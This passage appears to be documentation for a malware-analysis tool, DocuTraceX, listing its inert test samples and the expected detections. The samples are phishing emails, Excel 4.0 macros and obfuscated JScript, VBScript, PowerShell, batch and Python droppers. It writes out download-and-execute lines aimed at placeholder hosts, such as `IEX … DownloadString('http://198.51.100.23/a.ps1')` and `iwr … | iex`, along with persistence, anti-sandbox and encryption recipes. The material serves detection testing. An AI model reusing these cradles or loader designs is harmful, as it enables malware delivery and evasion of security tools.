| `email/sample_exchange_messageid.eml` | A **legitimate** supplier email sent from Microsoft 365: Exchange Online names the Message-ID after the mailbox server (`…@AM0PR00MB0002.eurprd00.prod.exchangelabs.com`), not after the From domain. `messageid_domain_mismatch` is kept as **info** context (*generated by Exchange Online*), with no score, no spoofing alert and no IOC. Its `Received` hops go from `…prod.exchangelabs.com` to `…outbound.protection.outlook.com`: Exchange Online's own domains, so no `received_chain_break`. SPF / DKIM / DMARC pass, verdict **clean**. |
| `email/sample_tenant_typosquat.eml` | Bank-details fraud from `grupoejernplo.example` ("rn" for "m": a typosquat of the victim's own domain) sent from a Microsoft 365 tenant (`X-MS-Exchange-CrossTenant-Id`, AuthAs Internal). When AZMap lists that tenant as a throw-away one — *Northwind Community College* holding the typosquat as a **Managed** domain plus unrelated and 4 removed domains (the tests mock this answer; DocuTraceX looks it up live), and tenant.fyi adds its other name *Quorvane Trading* and a fifth former domain with first / last seen (`TENANT_FYI_ANSWER` in the generator) — the tenant ID, `nwcollege0.onmicrosoft.com` and the former domains land in the IOCs tagged *tenant* — `tenant_sender_lookalike` (high: verified or not, it imitates your domain) and `tenant_domain_sprawl` fire, verdict **phishing**. Set `grupoejemplo.example` as an own domain in Settings to see it. |
| `email/sample_lure_attachments.eml` | A fake `RE:` with no thread, a ZIP flagged as **encrypted with its password in the body**, an **SVG with script** and a **calendar invite** with a link. Verdict **malicious**: `password_protected_attachment`, `svg_active_content`, `calendar_invite_links`, `fake_reply_thread`. |
| `archives/sample_many_files.zip` | An installer-style kit with **80 files**. Expected in **Nested**: all 80 children **analysed in depth** (there is no per-file cap), each with **Open analysis ↗**. Archives and MSIs are bounded by size only: 500 MB in all (`DOCUTRACEX_ARCHIVE_MAX_MB`), 100 MB per member. Optional caps for a slow machine (off by default): `DOCUTRACEX_NESTED_MAX_CHILDREN`, `DOCUTRACEX_NESTED_MAX_NODES`, `DOCUTRACEX_ARCHIVE_MAX_ENTRIES` — over them, children are *listed* (name, type, size, SHA-256, Open analysis, Folder / Download / Hex). |
| `archives/sample_deep_nesting.zip` | The invoice lure buried **15 archives deep** (`factura.zip › pago_1.zip › … › pago_14.zip › Factura_0187.js`, with a `leeme_N.txt` at every level), the way loaders hide the script from gateways that stop after a few levels. Expected in **Nested**: every level opened and analysed (before, analysis stopped at 12 levels); the JScript at the bottom with *js_wscript_shell*, *js_activex*, *js_lolbin* and `billing-portal.example/deep/stage11.ps1` in **IOCs**. A file equal to one it is inside (a file that contains itself) is shown and not opened again. Inert. |
| `email/sample.msg` | The same message as an Outlook `.msg` (MAPI streams, HTML body, the same attachments). |
| `email/sample_encrypted.eml` | Gateway evasion: `Factura_2026-0187.zip` (**WinZip AES**) holding a **password-protected** `.xlsm`, with *"La contraseña del archivo es: Fact2026"* in the body. DocuTraceX finds the password, opens the ZIP and the workbook, and analyses the macros inside (Nested tab). |
| `excel/sample_velvet.xlsm` | The macro workbook encrypted with Excel's built-in **`VelvetSweatshop`** password (opens without a prompt, scanners see only ciphertext): decrypted automatically, flagged high, and the decrypted copy analysed. |
| `excel/sample_xlm_staged.xlsm` `.xls` | A **staged Excel 4.0 macro** that never contains its download or command: `Auto_Open` checks the screen size and the OS (`GET.WORKSPACE(13)` / `(1)`, else `CLOSE`), a `FOR` loop decodes `rundll32.exe` (each character shifted by one), `FORMULA()` writes `=CALL("urlmon","URLDownloadToFileA",…)` with `cdn-update.example.net/files/factura_2026-0187.bin`, `=EXEC(…fac.dll,DllRegisterServer)` and `=HALT()` into column C, then `GOTO` jumps there. The same macro as XML (`.xlsm`) and as BIFF8 `FORMULA` records with Ptg tokens (`.xls`). The **XLM evaluator** (Content tab) resolves the URL and the full command and raises `xlm_resolved_download` / `xlm_resolved_launch` / `xlm_anti_analysis` / `xlm_self_modifying`; XLMMacroDeobfuscator misses the decoded `rundll32.exe`, which the comparison line shows. |

**Email rules and verdict.** Besides the built-in checks, every email goes
through the declarative rules of `docutracex/rules/email/*.yml` (plus your own in
`config/rules/email/*.yml`, which can add rules or override one by id): a
condition over the message's facts (sender, Reply-To, authentication, ESP,
thread, recipients, body lexicons in ES/EN/DE/FR/IT/PT, links already decoded
from the gateways — and their shape: the recipient pre-filled in the URL, kit-style
paths, unfilled merge tags, user-info and punycode tricks — attachments' bytes), a severity, a score and ATT&CK ids. The
**verdict** (*clean / suspicious / phishing / malicious*) adds the scores of the
rules and of the built-in findings, minus legitimacy signals (an authenticated
newsletter from a known ESP), and lists what raised and what lowered it;
*malicious* needs a payload or known-bad signal (smuggling, executable, implant
config, reputation feed hit…). A second pass after the whole case ran uses what
the attachments and links turned into (nested findings, C2 configurations).
Reputation lists (Settings → *Email reputation lists*, refreshed on start): free
webmail (Kikobeats, MIT — includes the mail.com vanity domains), disposable
(CC0), phishing domains / IPs (Phishing.Database, MIT), URLhaus hosts (CC0);
built in: big webmail providers, commonly abused TLDs, ESPs and their trackers,
legitimate hosting abused for phishing. Settings → *Email rules: your
organisation* takes your own domains (spoofing / look-alikes of them weigh most)
and extra brands.

## Deobfuscation demos (standalone scripts)

Dropped/attached scripts whose intent only shows **after deobfuscation** — one per engine, so uploading each exercises the "deobfuscate first, then analyse" path. All inert: the recovered payloads reference the same campaign indicators (`198.51.100.23/a.ps1`, `cdn-update.example.net`). Open **Components → the language tab**: the **Deobfuscated** view carries the recovered code (hits highlighted) with Folder/Download, and **Original (obfuscated)** is one click away.

| File | What you should see |
|---|---|
| `javascript/sample_dropper.js` | A `.js` whose whole body is `eval(unescape("%..%.."))` (one long run of percent escapes — the reference case). The multi-pass decoder peels it to a JScript dropper: `MSXML2.XMLHTTP` GET of `cdn-update.example.net`, then `WScript.Shell.Run` of `powershell … -enc <Base64>`. **JavaScript** tab. |
| `javascript/sample_encoded_loader.jse` | An encoded JScript loader with a plain comment line before the block. Decoded by the own decoder: `ServerXMLHTTP` GET of `https://billing-portal.example/f/2026-0187.js` → `eval`, and `powershell … iwr http://203.0.113.47/s.ps1 \| iex`; download, eval and PowerShell findings follow. |
| `javascript/sample_lookalike_domains.js` | A dropper config (inert JScript: it only echoes) for the **global domain-similarity engine**, which runs on the domains of any file type: `micr0soft-update.example` (brand embedded with look-alike characters), `docusing.example` (adjacent letters swapped: Damerau-Levenshtein 1, Levenshtein 2), `xn--pypal-4ve.example` (a Cyrillic `а` in *paypal*), the supplier `suministros-iberia.example` next to its one-letter twin `suministros-lberia.example`, and *outlook* misspelt inside longer names — `outloook-outlet.example` (a word one edit away) and `myoutlok365.example` (one edit, glued to other text) — next to the real `outlook.office.com`, which is a **generic legitimate service** (Settings) and is never reported. Shown in the **Look-alike domains** sub-tab; findings `domain_lookalike_brand` (high) and `domain_similar_in_case` (low). With your own domains in Settings, look-alikes of them are `domain_lookalike_own` (high). |
| `javascript/sample_obfuscatorio.js` | A `.js` obfuscated with **obfuscator.io** (string-array + rotator + accessor, control-flow flattening) — the scheme the pure-Python cascade can't flatten. With **webcrack** provisioned (portable Node), the Deobfuscated view shows the clean `function stage(){ … }` with the real URL, `powershell -enc …` and `ActiveXObject("WScript.Shell").Run`. **JavaScript** tab. |
| `javascript/sample_obfuscatorio_rc4.js` | obfuscator.io at its heaviest settings (base64 **and** RC4 string-array decoders over one rotated array, function wrappers, split strings, `transformObjectKeys`, proxy functions, numbers-to-expressions, control-flow flattening). DocuTraceX's own unpacker recovers it **without Node**: the Deobfuscated view shows the Factura 2026-0187 dropper — `MSXML2.XMLHTTP` GET of `http://cdn-update.example.net/invoice/factura-2026-0187.exe`, `ADODB.Stream` `SaveToFile`, `WScript.Shell.Run`. With webcrack provisioned the script note compares both. **JavaScript** tab. |
| `javascript/sample_wsh_activex_dropper.js` | A WSH dropper built on the ActiveX objects box-js emulates: config in a `Scripting.Dictionary`, `ServerXMLHTTP` GET of `http://cdn-update.example.net/invoice/factura-2026-0187.bin` saved with `ADODB.Stream` to `%TEMP%\factura.exe`, a WMI anti-VM query, `Win32_Process.Create`, `Shell.Application.ShellExecute`, a Run key, a Startup shortcut and a scheduled task. The own sandbox model records all of it **without Node** (JavaScript tab: *Seen in the sandbox*, findings `js_sandbox_command` / `_network` / `_drop` / `_persistence`); with box-js provisioned the note compares both. |
| `javascript/sample_obf_techniques.js` | JScript dropper stacking the obfuscation techniques DocuTraceX names: fake **jQuery header**, **arithmetic literals** `(40+20)`, a massive `\xNN` **escape block**, a custom **XOR decryptor** with a hard-coded key over a **numeric payload array**, **fromCharCode with arithmetic**, an **IIFE** fed a long string, and **anti-sandbox timing** (`WScript.Sleep` + a `Date` delta). **JavaScript** tab → *Confirmed obfuscation techniques*: 7 static + 4 resolved in the sandbox, including the decrypted (inert) PowerShell payload that targets `billing-portal.example`. |
| `javascript/sample_chain_dropper.js` | Three-language chain to see the **whole behaviour** — every decrypted stage becomes a **nested child** re-analysed by whatever fits it: the JScript XOR-decrypts a **VBScript** and drops it → the VBScript runs `powershell -enc …` → the PowerShell stager XOR-decrypts a base64 blob with a string key and inflates a **Deflate** stage that downloads `stage4.ps1` from `billing-portal.example` and starts `inv_viewer.exe`. **Nested** tab: `decrypted_js-xor-dec_….vbs` (🔓 decrypted stage, analysed as vbscript + powershell); the final URL lands in **IOCs**. |
| `javascript/sample_wsh_selfread.js` | JScript loader with the **WSH tricks** real droppers use: a `WScript.Sleep` + clock-delta **anti-sandbox** check (passed: the sandbox's Sleep advances a virtual clock), it **reads itself** (`WScript.ScriptFullName`) to pull a payload hidden in a trailing comment, **writes it as a `.ps1`** with FileSystemObject (captured whole → nested child) and launches it hidden through **WMI `Win32_Process.Create`**. The `.ps1` hides a download URL in a **XOR'ed number array held in variables** (`-bxor $rk1`, decimals with leading zeros) and the task-scheduler strings in a **hex-decoder helper** scriptblock, then registers a logon **scheduled task**. **JavaScript** tab (sandbox log: drop, WMI) → **Nested** (`.ps1` with `ps_download`/`ps_iex`, ↗ PowerShell) → **PowerShell** tab (the dropped `.ps1` with its layers: `xor-var-array`, `hex-helper`; scheduled task, `[scriptblock]::Create`) → **IOCs** (`stage5.ps1`). |
| `javascript/sample_js_loader.js` | **JScript dropper resolved statically** (inert): a reversed base64 string decoded through an MSXML `bin.base64` element + `ADODB.Stream` and run with `this['ev' + 'al']`; the second layer XORs a number array (key `fx0187`), turns it into bytes with `bin.base64` and saves it with `ADODB.Stream` to `%TEMP%\\factura_2026-0187.exe` (MZ stub), runs `powershell -enc` (a download cradle), asks `MSXML2.XMLHTTP` for a config and calls a function whose name it reads from the registry. Expected: **Resolution** with the second layer (`literal _b → reverse → base64 (MSXML bin.base64) → eval (called as this['ev' + 'al'])`), under it the PE (`number array d → xor(key k) → base64 → ADODB.Stream.SaveToFile`) and the `.ps1`; in **Nested** the `.js` layer with the PE and the `.ps1` below it; a **download** (`https://billing-portal.example/inv/js-config.json`) and a **dynamic call not resolved** (`HKCU\\Software\\Factura0187\\fn`). |
| `javascript/sample_wsh_emulated.js` | **JScript dropper for the emulators** (inert): the XOR key is a checksum the script computes in a 3-million-turn busy loop (the anti-emulation trick of real droppers); the decoded VBScript (downloads `https://billing-portal.example/inv/sync.ps1`) is written with `Scripting.FileSystemObject` to the temp folder and started through WMI `Win32_Process.Create`; an MZ stub is saved with `ADODB.Stream` and a `Run` key is registered. Expected: **Resolution** with the stub (`literal hx → base64 (MSXML bin.base64) → ADODB.Stream.SaveToFile`) and the loop as a **dynamic call not resolved** ("a busy loop against emulators: its result is left to the sandbox") — the static evaluation does not make up the VBScript with a wrong key. With emulation on, **Seen in the sandbox** lists what V8 saw and, with the optional **box-js** provisioned, what box-js saw too (files, the `RegWrite` of the `Run` key, the command); the VBScript is a **Nested** child. |
| `javascript/sample_msxml_dropper.js` | The classic **binary drop** of JScript/VBScript loaders: a PE (inert stub) in base64 decoded through **MSXML** (`createElement` + `dataType = "bin.base64"` + `nodeTypedValue`), written with a **binary `ADODB.Stream`** to `%TEMP%\\invoice_viewer.exe` and run. **JavaScript** tab: `js_sandbox_b64_decode`, `js_sandbox_drop`, `js_sandbox_command`. **Nested**: the dropped `.exe`, byte-identical (recipe `js sandbox → wrote invoice_viewer.exe → exe`). |
| `javascript/sample_js_b85_decoder.js` | **Custom base85 decoder loop** (inert), the Snake Keylogger JScript stage of 2025: the payload in a custom base85 alphabet, decoded by a hand-written loop (`v = v * 85 + d` … `out.push(…)`) of ~17 000 rounds that only computes numbers into an array, then turned into base64 text and written to `%TEMP%`. Expected: **Resolution** with the whole base64 text (not cut as a busy loop); **Nested**: the EXE (*base64 (the text it writes)*), the inert XWorm client (padded with zeros); **C2**: `invoice-sync.example.net:7000`, `203.0.113.47:7000`. |
| `javascript/sample_wsh_regexp_xor.js` | A WSH dropper that cleans its payload with **`VBScript.RegExp`** (`Pattern = "\s+"`, `Global`, `Replace`), decodes base64 through MSXML + `ADODB.Stream`, XORs it with a text key, decodes base64 again and writes a `.ps1` it runs with `powershell -File`. **JavaScript** tab: the pipeline followed; **Nested**: the PowerShell — the HMAC-checked loader below — and its next stage. |
| `powershell/sample_xor_stager.ps1` | The PowerShell stager alone: base64 + `-bxor` loop with a string key → Deflate (`MemoryStream` in a variable) → final `IEX DownloadString` + `Start-Process`, plus a URL hidden in a number array `[char]($_ -bxor 0x2a)`. **PowerShell** tab. **Nested**: the XOR stage (recipe `base64 → xor('inv')`) and inside it the Deflate stage (`base64 → deflate`) with the download findings. |
| `powershell/sample_decoy_filler.ps1` | **Decoy filler** (powershell). Inert: the same download (`https://factura-sync.example.net/pago.php?id=2026-0187`, built by one small helper that **is** called) buried under 80 decoy functions nothing calls (~98 % of the script). Expected: `powershell_resolved_download` and `powershell_decoy_code` (*…% of the script is code that never runs: 80 function(s) defined and never called*). |
| `powershell/sample_hex_herestring.ps1` | A loader that keeps its next stage as **hex in a here-string** split over lines and the XOR key as another hex here-string, decoded by script blocks (the shape of a real AgentTesla loader). **Nested**: the stage (recipe `hex here-string → xor(key …) → text`) and, inside it, the inert MZ stub twice: from its decimal byte array and from `$encodedBlob` (recipe `base64 → xor(key …) → base64 → exe`: the key that turns the blob into base64 of a file wins over a single byte that only gives printable junk). |
| `powershell/sample_encoded_blobs.ps1` | PowerShell whose data hides in literals its **own helper functions** decode, so the static deobfuscator leaves them encoded: a base64 of a **GZIP'ed config** (with the C2 URL `billing-portal.example/inv/c2`), an **encrypted-looking blob** and a **hex-encoded PE** (MZ + text stub, inert). **Nested**: every decoded literal becomes a child — the inflated config text (its URL lands in **IOCs**), the opaque blob (*opaque data · entropy ≈ 7.7*) and the `.exe`. |
| `powershell/sample_ps_dynamic_dropper.ps1` | PowerShell dropper (inert) for the Dynamic tab's **extended mode** (box-ps): builds `https://factura-sync.example.net/pago.php` in pieces, writes a `MZ` + text stub to `%TEMP%\factura_update.exe`, pretends the request and starts the stub with `FACTURA20260187`. Expected: **Dynamic** → run it → box-ps trace with `[System.IO.File]::WriteAllBytes`, `Invoke-WebRequest` (network, IOC `https://factura-sync.example.net/pago.php`) and `Start-Process`; dumps `<sha8>_factura_update.exe` and `layers.ps1` (also in Nested). Needs an image created after `prepare_dtx.sh` installed box-ps. |
| `powershell/sample_ps_pinvoke_loader.ps1` | A PowerShell in-memory loader on P/Invoke: `Add-Type` with `[DllImport]` externs (`VirtualAlloc`, `VirtualProtect`, `CreateThread`, `GetProcAddress`, an `EntryPoint` alias), `Marshal.Copy` of an MZ text stub, `WinExec` through `GetDelegateForFunctionPointer`. **Dynamic** tab, extended mode: runs under winmock's PowerShell adapter — the stub becomes a dump (*code the script runs through CreateThread*), `cmd.exe /c start factura.exe` a process event. Inert. |
| `javascript/sample_node_ffi_loader.js` | A loader for Node on FFI packages: `koffi` (`VirtualAlloc`, `RtlMoveMemory` of an MZ text stub, `CreateThread`) and `ffi-napi` (`ShellExecuteA` of `cmd /c start factura.exe`, a Run key with `RegSetKeyValueA`). **Dynamic** tab, extended mode: runs under winmock's Node adapter — the stub becomes a dump, the command and the Run key events. Inert. |
| `powershell/sample_crypto_loader.ps1` | PowerShell loader whose stages are **encrypted with key material written in the script**: a PE (inert stub) **XOR'ed with one byte**, a GZIP'ed config under **AES-256-CBC** with `[byte[]]` key/IV arrays (decrypted by its own helper, so the deobfuscator can't fold it), and a payload in a **SecureString** exported with `-Key (1..32)`. **PowerShell** tab: the SecureString decrypted in place (`securestring`, URL `ss-stage.ps1`). **Nested**: the `.exe` (recipe `base64 → xor(0x5a) → exe`) and the config (recipe `base64 → aes-256-cbc(…) → gzip → text`, URL `aes-c2` in **IOCs**). |
| `powershell/sample_ps_vault_loader.ps1` | **PowerShell vault with .NET semantics** (inert), the shape of the JS → PowerShell chains in front of XWorm / AsyncRAT in late 2025: blocks shuffled with an LCG permutation (`[int[]]::new`, `[Buffer]::BlockCopy`), a keystream with 32-bit `-shl` and `-7 % 3 = -1`, a counter table filled with `$c[$i % 4]++`, a GZip stream read 4 KB at a time, then `NewScriptBlock(...)` run with the bytes as argument, which compiles a C# binder (`Add-Type`, only when `'InvoiceBinder' -as [type]` is null) and calls `[InvoiceBinder]::Bind` → `Assembly.Load`. Expected: **Resolution** with the script block, the C# source and the PE (*[InvoiceBinder]::Bind → Assembly.Load*); **Nested**: the inert XWorm client; **C2**: `invoice-sync.example.net:7000`, `203.0.113.47:7000`. |
| `powershell/sample_ps_hmac_aes_loader.ps1` | A loader that checks an **HMAC-SHA256** of its payload (compared byte by byte) before decrypting it (AES-256-CBC, `CryptoStream` in write mode) and running it as a ScriptBlock; payload, MAC, key and IV in here-strings. **PowerShell** tab: the check passes and the next stage comes out (download URL `cdn-update.example.net/factura/0187/stage3.ps1` in **IOCs**). |
| `powershell/sample_ps_msap_dropper.ps1` | A dropper that writes a small native loader and its data file to `%TEMP%` and runs the loader. The data file is an **MSAP container** (`MSAP` · version · nonce · encrypted `MSAPTOK` token · encrypted payload); the loader builds the key on its stack byte by byte, and the plaintext is a Windows Compression API buffer (XPRESS Huffman, cabinet.dll `Decompress`). **Nested**: the two dropped files and, under the PowerShell, `…_payload.exe` (recipe: the key read from the loader's stack strings, checked by the token → XPRESS Huffman) — an inert Lumma-shaped stub; **C2**: `factura-cdn.example`, `pago-seguro.example`, `visor-docs.example`. |
| `powershell/sample_layered_loader.ps1` | **Two-layer PowerShell loader** (the shape of a real one, inert). Layer 1: the next stage in a here-string → base64 → **AES-256-CBC** with key and IV in here-strings, passed through helper functions with parameters → **SHA-256 integrity check** → GZip → `[ScriptBlock]::Create` → run. Layer 2 waits in a loop until `aspnet_compiler` is not running, rebuilds a "loader DLL" (base64 → XOR with a text key → base64) and a "payload" (`[byte[]]` of decimals) and hands both to `Factura.Loader.Run` by reflection with `aspnet_compiler.exe` as the host. The **static evaluator** resolves it all: **Nested** has the stage-2 `.ps1` (recipe `here-string $P → base64 → … aes-256-cbc(key $K, iv $V) → … gzip → … ScriptBlock::Create`) and, under it, the DLL and the PE (*argument of Factura.Loader.Run*). Findings: *ps_resolved_stages*, *ps_layered_loader_integrity*; on the stage: *ps_reflective_invoke*, *ps_reflective_host_injection*, *ps_process_watch_loop*. |
| `powershell/sample_computed_names.ps1` | **Commands with computed names** (inert): `Invoke-Expression` reached as `("Inv"+"oke-Ex"+"pression")`, with `-f`, from `$env:ComSpec[4,15,25]`, with `gcm I*e-E*n`, an alias, backticks, a reversed string and `-enc`; `New-Object ('Net.Web'+'Client')` and `.('Down'+'loadString')`. Expected: the 7 stages (Write-Host lines) resolved, a **download** finding (`https://billing-portal.example/inv/s3.ps1`, WebClient.DownloadString, *runs it as code*) and a **dynamic call not resolved**: the command name is read from the victim's registry (`HKCU:\Software\Factura0187`), with why. The **Resolution** tab lists the 7 stages with how each name was written, the download and the call not resolved. |
| `powershell/sample_blind_keys.ps1` | **Blind key trials** (inert): three payloads decrypted by a module the sample does not carry (`Import-Module .\\FacturaCrypto.psm1`: `Unprotect-Factura`, `Unprotect-Legacy`, `Unprotect-Stream`), so no evaluator can follow them; their passwords are in the script. Expected: three PE children in **Nested**, each with the key that opened it — `aes-256-cbc(key sha256('Factura#2026-0187'), iv zero)`, `3des-ecb(key md5('clave-0187'))`, `rc4(key 'Proveedor0187')`. |
| `powershell/sample_invoke_obfuscation.ps1` | Invoke-Obfuscation-style launcher with four layers: an aliased `Invoke-Expression` running a string reversed with `[regex]::Matches(…,'RightToLeft')`; then `&(gcm *ke-e*)` with `-replace 'Qz7',[char]39`; then `iex` built from `$PSHome[4]+$PSHome[30]+'x'` over octal char codes split on `~`; then `$env:ComSpec[4,15,25]-join''` over a reversed string. **PowerShell** tab: `ps_invoke_obfuscation` and the clean invoice downloader. **IOCs**: `billing.invoice-portal.example` and `203.0.113.17`. |
| `vbscript/sample_vbs_parent_cargo.vbs` | **VBS → JScript that reads the dropper** (inert), the chain of 2025 in front of Snake Keylogger / XWorm: the payload is in the VBS's own comment lines (`'Z…`, between `/*PLD_S` and `PLD_E*/`); the VBS writes a JScript file **named `.vbs`** (`ADODB.Stream.SaveToFile`) and runs `wscript //e:jscript <file> "<its own path>"`; the JScript reads `WScript.Arguments(0)`, collects the `'Z` lines and writes the block as base64 text. Expected: **Nested** — the JScript stage (read as JScript, its argument naming the sample above it), the base64 text written as the EXE (recipe *base64 (the text it writes)*), the inert XWorm client; **C2**: `invoice-sync.example.net:7000`, `203.0.113.47:7000`. |
| `vbscript/sample_decoy_filler.vbs` | **Decoy filler** (vbscript). Inert: the same download (`https://factura-sync.example.net/pago.php?id=2026-0187`, built by one small helper that **is** called) buried under 80 decoy functions nothing calls (~98 % of the script). Expected: `vbscript_resolved_download` and `vbscript_decoy_code` (*…% of the script is code that never runs: 80 function(s) defined and never called*). |
| `vbscript/sample_xor_loader.vbs` | VBScript loader with the classic **decryptor loop**. The stage is hex text built with `d = d & "…"` lines, XOR'ed with the string key `Factura0613` inside `For i = 1 To Len(d) Step 2 … Chr(CLng("&H" & Mid(d,i,2)) Xor Asc(Mid(k,…)))`, and run with `Execute s`. Inside the stage: `Replace`, `StrReverse` and `Chr(83 Xor 0)` hide an `MSXML2.XMLHTTP` download of the invoice and a hidden PowerShell. **VBScript** tab: methods `xor-loop`, `execute-variable` and the clean stage (plus ViperMonkey emulation when provisioned). **IOCs**: `invoice-cdn.example`, `198.51.100.23`. |
| `vbscript/sample_vbs_loader.vbs` | **VBScript dropper resolved statically** (inert): a function splits a reversed list of numbers and turns each one, minus 7, into a character (`ChrW`) for `Execute`; the second layer strips junk from a base64 string (`Replace`), decodes it through MSXML `bin.base64` and saves it with `ADODB.Stream` to `%TEMP%\\factura_2026-0187.exe` (MZ stub), starts `cmd /c certutil -urlcache` through WMI `Win32_Process.Create`, asks `MSXML2.XMLHTTP` for a config and runs `Execute` of a registry value. Expected: **Resolution** with the second layer (`literal d → reverse → sub(7) → Execute`), under it the PE (`replace → base64 (MSXML bin.base64) → ADODB.Stream.SaveToFile`); **Nested**: the `.vbs` layer with the PE below; **downloads** `…/inv/vbs-stage3.txt` (certutil) and `…/inv/vbs-config.json`; a **dynamic call not resolved** (`HKCU\\Software\\Factura0187\\next`). |
| `batch/sample_dosfuscation.bat` | Batch launcher with **DOSfuscation**: `powershell` rebuilt by a FOR-loop index list over the scrambled set `lrhweops`, the URL reversed with `for /L … (N,-1,0)`, `cmd` sliced from `%COMSPEC:~-n,1%`, and an inline `set` chain in `cmd /V:ON /C "…&&…"` with caret and `""` noise. **Batch** tab: methods `for-loop decode`, `builtin-var slicing`, `quote noise` and the clean `call powershell -w hidden -c iwr …`. **IOCs**: `invoice-files.example`. |
| `batch/sample_bat_parent_args.bat` | **Batch → PowerShell that reads the batch** (inert): the batch writes a small `.ps1` (`echo … > %TEMP%\fct0187.ps1`) and runs `powershell -File fct0187.ps1 "%~f0"`; the script reads `Get-Content $args[0]`, keeps the batch's `::P:` lines and decodes the base64 into an EXE (`[IO.File]::WriteAllBytes`). Expected: **Nested** — the `.ps1` stage (its `$args` naming the sample above it), the EXE, the inert XWorm client; **C2**: `invoice-sync.example.net:7000`, `203.0.113.47:7000`. |
| `batch/sample_bat_selfread_csloader.bat` | **Self-reading batch + C# loader** (inert), the XWorm chain of 2025: junk `set` lines, then `type "%~f0" \| powershell … $l=@($input); [scriptblock]::Create($l[N..]…)` — PowerShell runs the batch's own tail. The tail exits on a virtual machine (`if($s -contains $true){exit}`), XOR-decodes a C# class (`New-Object byte[] $ld.Length`), compiles it with `Add-Type` and calls `[FacturaSync]::Run([byte[]]$enc)`: salt \| IV \| ciphertext, AES-256-CBC with a PBKDF2-SHA256 key (100 000 rounds) from a `(char)` password. Expected: **Resolution** with the tail (*its own lines from N on*), the C# source (*Add-Type*) and the PE (*[FacturaSync]::Run → Assembly.Load*, recipe with the PBKDF2 parameters); **Nested**: the inert XWorm client; **C2**: `invoice-sync.example.net:7000`, `203.0.113.47:7000`. |
| `batch/sample_bat_loader.bat` | **Batch dropper resolved statically** (inert): words hidden in `%c:~n,1%` substrings and `!v!`, a `.vbs` written line by line with `echo … >> %TEMP%\\fx.vbs` and run with `wscript`, the base64 block appended to the script decoded with `certutil -decode "%~f0"` into `%TEMP%\\factura_2026-0187.exe` (MZ stub) and started, a cradle piped into `powershell -`, a `bitsadmin` download and a command read from the registry (`for /f` over `reg query`). Expected: **Resolution** with the `.vbs` (`echo lines >> fx.vbs → writes and runs (wscript …)`), the PE (`the script's own file → base64 (certutil -decode) → writes and runs`) and the piped PowerShell; **Nested**: the `.vbs` (its own Resolution: the PowerShell it runs) and the PE; a **download** (`…/inv/bat-cfg.dat`) and a **dynamic call not resolved** (`reg query HKCU\\Software\\Factura0187`). |
| `python/sample_exec_chain.py` | Python dropper inside the **exec chain** that public obfuscators produce: an `lzma` + `base85` layer, then a lambda that reverses base64 + `zlib`, then 3 × `zlib.decompress(base64.b64decode(…))`. **Python** tab: `py_exec_layers` (5 layers, recipe shown) and the clean core, which downloads the invoice with `urllib` and starts it hidden. **IOCs**: `invoice-sync.example`, `203.0.113.50`. |
| `python/sample_py_loader.py` | **Python loader resolved statically** (inert): a lambda that reverses base64 + `zlib`, run through `getattr(__builtins__, 'ex'+'ec')`; then `exec` of `lzma(base85)`; then AES-256-CBC (PyCryptodome) + a XOR 0x37 comprehension handed to `ctypes` `RtlMoveMemory`. Expected: **Resolution** with 2 exec stages and, under them, the `MZ` stub (`base64 → aes-256-cbc → xor(0x37) → ctypes …RtlMoveMemory`) as a PE in **Nested**; a **download** (`https://billing-portal.example/inv/py-config.json`) and a **dynamic call not resolved** (the kernel32 function name is read from the `FX_API` environment variable). |
| `windows-pe/sample_lief_helper.dll` | Minimal, inert PE32+ DLL (its only code is `ret`) built for **LIEF**. It has a CodeView **PDB path** (`C:\Users\jmartin\source\repos\InvoiceSync\…\invoice_helper.pdb`), a **forwarded export** `GetFileVersionInfoW → version.GetFileVersionInfoW` (proxy-DLL pattern), a manifest with `requireAdministrator` + `autoElevate`, a wrong header **checksum** and an 8 KB high-entropy **overlay**. **Binary** tab → **LIEF**: `lief_pdb_path`, `lief_forwarded_exports`, `lief_manifest_autoelevate`, `lief_checksum_mismatch`, `lief_overlay_encrypted`. **IOCs**: the PDB path. |
| `windows-pe/sample_signed_bootstrapper.exe` | *InvoiceSync Setup*, shaped like a **legitimate** signed installer bootstrapper: its client (signed-looking too) as a file in `RT_RCDATA`, only the imports any C runtime has (LoadLibrary / GetProcAddress / IsDebuggerPresent), a **reproducible build** (its "compile date" is a hash that reads as 2063) and .NET member names in its strings (`IntPtr.Zero`, `InvoiceSync.Client.Cloud`, `default.cab`). The analysis keeps it calm: the client is *stored as it is* (`pe:resource_file`, info — not *stego*), imports **low**, *compiled: not a date (reproducible build)*, no `pe_masquerade` for the extracted client, none of those strings as IOCs; `pe_embedded_pe` stays **medium** only because the (inert) signature cannot be verified — with a valid one it is low. Its signature is **not counted as an overlay** (no `pe_overlay` / `lief_overlay_encrypted`); bytes stamped *after* a signature would give `pe_data_after_signature` (medium). |
| `windows-pe/sample_resource_images.exe` | *FacturaViewer.exe* carrying the images droppers usually keep in their native resources: a logo as `RT_BITMAP` (rebuilt as a `.bmp`), a PDF-looking icon as `RT_ICON` (wrapped as an `.ico`) and a splash PNG in `RT_RCDATA`. None hides anything; they still appear in **Nested** as *🖼 image (PE resource)* with the resource they came from, so the analyst can look at them (Folder / Download / Hex). |
| `word/sample_media.docx` | A Word document whose only body is a picture — the *"pulse HABILITAR CONTENIDO para ver la factura"* lure — in `word/media/image1.png`. It appears in **Nested** as *🖼 image (Office media)*, so the lure itself can be seen. |
| `windows-pe/sample_bloated_section.exe` | **Binary padding inside a section** (no overlay): a stub whose `.data` is 6 MB of zeros. **Binary → Debloat** runs the per-section compression check (it used to fail with *unexpected keyword argument 'end'* on debloat ≥ 1.7) and reports the result; no error. |
| `windows-pe/sample_bloated_invoice.exe` | **Binary padding** (T1027.001): the LIEF helper DLL inflated to ~24 MB with a zero-filled overlay, so size-limited scanners and sandboxes skip it. The **Binary → Debloat** tab shows `padded` ("Single repeated byte in overlay", 24 MB → 15 KB) and the finding `pe_bloated`; unpacking, FLOSS and capa are skipped on the padded file. **Nested** has the real binary (recipe `debloat → …`) with its full PE/LIEF analysis (`lief_forwarded_exports`, PDB path…). **Code** analyses only that clean child; the padded original is listed as *analysed in its clean child*. |
| `powershell/sample_stage2.ps1` | A PowerShell stage-2 loader hidden behind backticks (`` I`E`X ``) + Base64 (`[Convert]::FromBase64String`). Deobfuscates to `IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')`. With **box-ps** provisioned (portable PowerShell Core), the PowerShell tab also shows a **Sandbox** section with the emulated behaviour. **PowerShell** tab. |
